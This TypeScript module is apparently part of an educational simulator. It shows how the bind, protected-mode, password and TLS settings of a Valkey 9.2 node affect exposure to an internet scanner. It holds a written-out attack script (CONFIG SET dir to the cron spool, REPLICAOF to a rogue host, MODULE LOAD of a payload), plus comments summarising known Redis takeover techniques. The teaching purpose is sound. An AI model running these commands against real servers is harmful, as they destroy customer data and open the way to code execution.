import type { Params } from '../../types'
import type { ConfigFile, SimContext, Stat } from '../types'
import { COLORS, p } from '../types'

// ── Exposing a Valkey node: bind, protected-mode, the default user, protected configs, REPLICAOF and TLS ──
//
// Valkey 9.2 valkey.conf (branch 9.2): the shipped file sets `bind 127.0.0.1 -::1` (loopback only) and warns that
// binding every interface on a host exposed to the internet exposes the instance to everybody; `protected-mode yes`:
// "When protected mode is on and the default user has no password, the server only accepts local connections";
// `enable-protected-configs no`, `enable-debug-command no` and `enable-module-command no` are the defaults, so files
// the server writes to ('dir', 'dbfilename') cannot be changed at runtime and MODULE is blocked; TLS is off until
// `tls-port` is set, `port 0` disables the plaintext port, and `tls-auth-clients` defaults to yes (clients must
// present a valid certificate); `replica-read-only yes`.
// src/networking.c (9.2), clientAcceptHandler: if protected_mode is on and the default user has the nopass flag, a
// connection that is not from loopback or a Unix socket gets "-DENIED Running in protected mode ..." and is closed.
// The check does not look at bind, so a node bound to a private address with no password refuses its remote app too.
// src/acl.c (9.2), ACLCreateDefaultUser: the default user is "+@all ~* &* on nopass alldbs", so every new connection
// is authenticated as a user that may run every command. src/config.c: CONFIG SET of a PROTECTED_CONFIG ('dir',
// 'dbfilename') fails with "can't set protected config" unless enable-protected-configs allows it; protected-mode and
// requirepass are ordinary MODIFIABLE_CONFIG. src/server.c: MODULE gets "MODULE command not allowed" unless
// enable-module-command allows it; without AUTH a password-protected server answers "-NOAUTH Authentication required."
// valkey.io REPLICAOF: "REPLICAOF hostname port will make the server a replica of another server ... discarding the
// old dataset"; src/replication.c logs "PRIMARY <-> REPLICA sync: Flushing old data". valkey.io Security: Valkey is
// designed for trusted clients in trusted environments; a single FLUSHALL from an external attacker deletes the data
// set; AUTH is sent unencrypted unless TLS is enabled. Trend Micro (2020), "Exposed Redis Instances Abused for Remote
// Code Execution, Cryptocurrency Mining": attackers scan port 6379 with masscan, try a list of weak passwords, then
// use CONFIG SET dir /var/spool/cron with dbfilename root, or SLAVEOF to a rogue master followed by MODULE LOAD.
//
// The story: a provider runs one customer's Valkey 9.2 node on a VM with two interfaces, a private 10.0.1.5 shared
// with the customer's app (10.0.2.20) and a public 203.0.113.7 with no firewall in front of port 6379. An internet
// scanner runs this example's four-command script against every public address: INFO, CONFIG SET dir, REPLICAOF to
// its rogue primary, MODULE LOAD.
// Simplifications, all this example's: the public address sits on its own interface (as on many VPS hosts), not
// translated to the private one as on EC2; the app sends 2000 commands a second, a quarter of them writes, against
// 40000 keys; the password is long and random, so the scanner's guesses all fail; with TLS the app holds a client
// certificate from the node's CA and the scanner holds none; nobody else on the private network is attacking. ACL
// users other than default, backups and the old CONFIG SET dir attack on servers that allow it are described, not
// modelled.

export type VksecListen = 'loopback' | 'private' | 'all'
export type VksecAuth = 'none' | 'password' | 'tls'
export interface VksecSetup { listen: VksecListen; protected: boolean; auth: VksecAuth }
export type VksecReply = 'refused' | 'denied' | 'handshake' | 'noauth' | 'open'
export type VksecApp = 'refused' | 'denied' | 'ok' | 'readonly'

/** This example's workload and dataset. */
export const VKSEC_APP_CPS = 2000
export const VKSEC_WRITE_SHARE = 0.25
export const VKSEC_KEYS = 40000
export const VKSEC_PRIVATE_IP = '10.0.1.5'
export const VKSEC_PUBLIC_IP = '203.0.113.7'
export const VKSEC_APP_IP = '10.0.2.20'
export const VKSEC_SCANNER_IP = '198.51.100.23'
export const VKSEC_ROGUE_IP = '198.51.100.66'
/** The scanner's script, in order. */
export const VKSEC_SCRIPT = ['INFO server', 'CONFIG SET dir /var/spool/cron', 'REPLICAOF 198.51.100.66 6379', 'MODULE LOAD /tmp/exp.so'] as const

const LISTEN = new Set<VksecListen>(['loopback', 'private', 'all'])
const AUTH = new Set<VksecAuth>(['none', 'password', 'tls'])

export function vksecParams(params: Params): VksecSetup {
  const listen = String(p(params, 'listen', 'loopback')) as VksecListen
  const auth = String(p(params, 'auth', 'none')) as VksecAuth
  return {
    listen: LISTEN.has(listen) ? listen : 'loopback',
    protected: Boolean(p(params, 'protected', true)),
    auth: AUTH.has(auth) ? auth : 'none',
  }
}

export function vksecOutcome(s: VksecSetup) {
  const nopass = s.auth === 'none'
  /** clientAcceptHandler: protected mode plus a passwordless default user refuses every non-loopback client. */
  const protectedActive = s.protected && nopass
  const appReaches = s.listen !== 'loopback'
  const internetReaches = s.listen === 'all'
  const scanner: VksecReply = !internetReaches ? 'refused'
    : protectedActive ? 'denied'
      : s.auth === 'tls' ? 'handshake'
        : s.auth === 'password' ? 'noauth'
          : 'open'
  const takeover = scanner === 'open'
  const app: VksecApp = !appReaches ? 'refused' : protectedActive ? 'denied' : takeover ? 'readonly' : 'ok'
  const appOk = app === 'ok' ? VKSEC_APP_CPS : app === 'readonly' ? Math.round(VKSEC_APP_CPS * (1 - VKSEC_WRITE_SHARE)) : 0
  const connected = app === 'ok' || app === 'readonly'
  const plaintext = connected && s.auth !== 'tls' ? VKSEC_APP_CPS : 0
  /** INFO and REPLICAOF succeed; CONFIG SET dir and MODULE LOAD are refused by the default hardening. */
  const accepted = takeover ? 2 : 0
  const lost = takeover ? VKSEC_KEYS : 0
  const listening = s.listen === 'loopback' ? '127.0.0.1 and ::1' : s.listen === 'private' ? VKSEC_PRIVATE_IP : 'every interface'
  const protectedMode = !s.protected ? 'off' : protectedActive ? 'on, refusing remote' : 'on, idle: password set'
  const scannerReply = {
    refused: 'connection refused',
    denied: '-DENIED protected mode',
    handshake: 'TLS handshake failed',
    noauth: '-NOAUTH, guesses fail',
    open: '+OK: full access',
  }[scanner]
  const appReply = {
    refused: 'refused: nothing listens',
    denied: '-DENIED protected mode',
    ok: s.auth === 'tls' ? 'OK over TLS' : 'OK',
    readonly: 'writes get -READONLY',
  }[app]
  const wire = !connected ? 'nothing sent' : s.auth === 'tls' ? 'encrypted' : s.auth === 'password' ? 'AUTH and values readable' : 'values readable'
  return {
    ...s,
    nopass,
    protectedActive,
    appReaches,
    internetReaches,
    scanner,
    scannerReply,
    takeover,
    app,
    appReply,
    appOk,
    connected,
    plaintext,
    accepted,
    lost,
    listening,
    protectedMode,
    wire,
    rogue: takeover ? 'full sync: node replaced' : 'no connection',
  }
}

type Step = (ctx: SimContext) => void

function vksecSteps(s: VksecSetup): Step[] {
  const o = vksecOutcome(s)
  const appStep: Step = (ctx) => {
    if (!o.appReaches) {
      ctx.emit({ hops: ['app', 'net', 'valkey'], color: COLORS.request, tag: `connect ${VKSEC_PRIVATE_IP}:6379`, dropAt: 2, dropTag: 'connection refused' })
      ctx.log('app', `connect ${VKSEC_PRIVATE_IP}:6379: Connection refused (Valkey listens on 127.0.0.1 and ::1 only)`, 'err')
      return
    }
    if (o.app === 'denied') {
      ctx.emit({ hops: ['app', 'net', 'valkey'], color: COLORS.request, tag: 'GET session:42', back: true, backColor: COLORS.error, backTag: '-DENIED' })
      ctx.log('app', '-DENIED Running in protected mode because protected mode is enabled and no password is set for the default user.', 'err')
      ctx.log('valkey', `connection from ${VKSEC_APP_IP} is not loopback: refused and closed`, 'warn')
      return
    }
    const tag = s.auth === 'tls' ? 'TLS + AUTH, GET' : s.auth === 'password' ? 'AUTH <password>, GET' : 'GET session:42'
    ctx.emit({ hops: ['app', 'net', 'valkey'], color: COLORS.request, tag, back: true, backColor: COLORS.hit })
    if (o.app === 'readonly') {
      ctx.emit({ hops: ['app', 'net', 'valkey'], color: COLORS.request, tag: 'SET cart:7', back: true, backColor: COLORS.error, backTag: '-READONLY', delay: 0.4 })
      ctx.log('app', "-READONLY You can't write against a read only replica.", 'err')
    } else ctx.log('app', `${o.appOk} commands/s answered${s.auth === 'tls' ? ' over TLS' : ''}`, 'ok')
    if (o.plaintext) ctx.log('net', s.auth === 'password' ? 'tcpdump on the segment shows AUTH, the password and every value' : 'tcpdump on the segment shows every key and value', 'warn')
    else ctx.log('net', 'TLS records only: nothing readable', 'info')
  }
  const scan: Step = (ctx) => {
    if (o.scanner === 'refused') {
      ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: `SYN ${VKSEC_PUBLIC_IP}:6379`, dropAt: 1, dropTag: 'refused' })
      ctx.log('scanner', `${VKSEC_PUBLIC_IP}:6379 closed: Valkey does not listen on the public address`, 'info')
      return
    }
    if (o.scanner === 'denied') {
      ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: 'INFO server', back: true, backColor: COLORS.error, backTag: '-DENIED' })
      ctx.log('scanner', `${VKSEC_PUBLIC_IP}:6379 open, but -DENIED: protected mode`, 'info')
      return
    }
    if (o.scanner === 'handshake') {
      ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: 'TLS ClientHello', back: true, backColor: COLORS.error, backTag: 'no client certificate' })
      ctx.log('valkey', `Error accepting a client connection from ${VKSEC_SCANNER_IP}: TLS handshake failed`, 'warn')
      return
    }
    if (o.scanner === 'noauth') {
      ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: 'INFO server', back: true, backColor: COLORS.error, backTag: '-NOAUTH' })
      ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: 'AUTH redis, AUTH 123456 ...', back: true, backColor: COLORS.error, backTag: '-WRONGPASS', delay: 0.4 })
      ctx.log('scanner', 'NOAUTH Authentication required; every guess from the list: WRONGPASS', 'info')
      return
    }
    ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: 'INFO server', back: true, backColor: COLORS.hit, backTag: 'valkey_version:9.2' })
    ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: 'CONFIG SET dir /var/spool/cron', back: true, backColor: COLORS.error, backTag: 'protected config', delay: 0.4 })
    ctx.log('scanner', '+OK: no AUTH needed, the default user may run every command', 'err')
    ctx.log('valkey', "-ERR CONFIG SET failed (possibly related to argument 'dir') - can't set protected config", 'ok')
  }
  const rogue: Step = (ctx) => {
    if (!o.takeover) {
      ctx.log('rogue', 'never contacted', 'info')
      ctx.log('valkey', `${o.lost} customer keys lost`, 'ok')
      return
    }
    ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: `REPLICAOF ${VKSEC_ROGUE_IP} 6379`, back: true, backColor: COLORS.hit, backTag: '+OK' })
    ctx.emit({ hops: ['valkey', 'rogue'], color: COLORS.sync, tag: 'PSYNC', back: true, backColor: COLORS.error, backTag: 'full sync, rogue RDB', delay: 0.5 })
    ctx.log('valkey', `REPLICAOF ${VKSEC_ROGUE_IP}:6379 enabled (user request from '${VKSEC_SCANNER_IP}')`, 'err')
    ctx.log('valkey', 'PRIMARY <-> REPLICA sync: Flushing old data', 'err')
    ctx.log('valkey', `${VKSEC_KEYS} customer keys gone; the node is now a read-only replica of the rogue`, 'err')
  }
  const module: Step = (ctx) => {
    if (!o.takeover) return
    ctx.emit({ hops: ['scanner', 'valkey'], color: COLORS.request, tag: 'MODULE LOAD /tmp/exp.so', back: true, backColor: COLORS.error, backTag: 'MODULE not allowed' })
    ctx.log('valkey', 'MODULE command not allowed: enable-module-command is no', 'ok')
    ctx.log('scanner', `script: ${o.accepted} of ${VKSEC_SCRIPT.length} commands accepted`, 'warn')
  }
  return [appStep, scan, rogue, module, () => {}]
}

/** One step of the app's traffic and the scanner's script per cycle, then a pause before it repeats. */
export function vksecCycle(round: number, ctx: SimContext) {
  const steps = vksecSteps(vksecParams(ctx.params))
  const i = round % steps.length
  steps[i](ctx)
  return i === steps.length - 1 ? 2 : 1.6
}

export function vksecStats(ctx: SimContext): Stat[] {
  const o = vksecOutcome(vksecParams(ctx.params))
  return [
    { node: 'app', label: 'App commands OK/s', value: String(o.appOk), num: o.appOk, tone: o.app === 'ok' ? 'good' : 'bad' },
    { node: 'app', label: 'App connection', value: o.appReply, tone: o.app === 'ok' ? 'good' : 'bad' },
    { node: 'net', label: 'Plaintext commands/s', value: String(o.plaintext), num: o.plaintext, tone: o.plaintext ? 'bad' : 'good' },
    { node: 'net', label: 'On the wire', value: o.wire, tone: o.plaintext ? 'bad' : 'neutral' },
    { node: 'scanner', label: 'Reachable from internet', value: o.internetReaches ? 'yes, port 6379' : 'no', tone: o.internetReaches ? 'bad' : 'good' },
    { node: 'scanner', label: 'Scanner gets', value: o.scannerReply, tone: o.takeover ? 'bad' : 'good' },
    { node: 'scanner', label: 'Attack commands accepted', value: `${o.accepted} of ${VKSEC_SCRIPT.length}`, num: o.accepted, tone: o.accepted ? 'bad' : 'good' },
    { node: 'valkey', label: 'Customer keys lost', value: String(o.lost), num: o.lost, tone: o.lost ? 'bad' : 'good', failure: o.takeover ? 'Dataset replaced by a rogue primary' : undefined },
    { node: 'valkey', label: 'Listening on', value: o.listening },
    { node: 'valkey', label: 'Protected mode', value: o.protectedMode, tone: pmTone(o) },
    { node: 'valkey', label: 'CONFIG SET dir', value: 'refused: protected config', tone: 'good' },
    { node: 'rogue', label: 'Rogue primary', value: o.rogue, tone: o.takeover ? 'bad' : 'neutral' },
  ]
}

const pmTone = (o: ReturnType<typeof vksecOutcome>) => (!o.protected && o.nopass ? 'bad' as const : 'neutral' as const)

export function vksecConfig(ctx: SimContext): ConfigFile[] {
  const st = vksecParams(ctx.params)
  const o = vksecOutcome(st)
  const bind = st.listen === 'loopback' ? 'bind 127.0.0.1 -::1      # the shipped default' : st.listen === 'private' ? `bind ${VKSEC_PRIVATE_IP}` : 'bind * -::*              # every interface, public too'
  const lines = [
    bind,
    `protected-mode ${st.protected ? 'yes' : 'no'}`,
    st.auth === 'tls' ? 'port 0                   # no plaintext port' : 'port 6379',
  ]
  if (st.auth === 'tls') lines.push('tls-port 6379', 'tls-cert-file /etc/valkey/node.crt', 'tls-key-file /etc/valkey/node.key', 'tls-ca-cert-file /etc/valkey/ca.crt', 'tls-auth-clients yes     # the default')
  lines.push(st.auth === 'none' ? '# requirepass not set: default user is on nopass' : 'requirepass <32 random characters>')
  lines.push('# enable-protected-configs no   (default)', '# enable-module-command no      (default)', 'replica-read-only yes')
  const files: ConfigFile[] = [{ node: 'valkey', path: '/etc/valkey/valkey.conf', text: lines.join('\n') }]
  files.push({
    node: 'scanner',
    path: 'the scanner\'s script (this example)',
    text: [
      `masscan -p6379 ... -> ${VKSEC_PUBLIC_IP}: ${o.internetReaches ? 'open' : 'closed'}`,
      ...VKSEC_SCRIPT.map((c, i) => `${c.padEnd(34)}# ${!o.takeover ? (i === 0 ? o.scannerReply : 'not reached') : i === 0 || i === 2 ? '+OK' : i === 1 ? "can't set protected config" : 'MODULE command not allowed'}`),
    ].join('\n'),
  })
  files.push({
    node: 'app',
    path: 'this example',
    text: [
      `app ${VKSEC_APP_IP} -> ${VKSEC_PRIVATE_IP}:6379, ${VKSEC_APP_CPS} commands/s, a quarter writes`,
      `${VKSEC_KEYS} customer keys on the node`,
      `app: ${o.appReply}; customer keys lost: ${o.lost}`,
    ].join('\n'),
  })
  return files
}
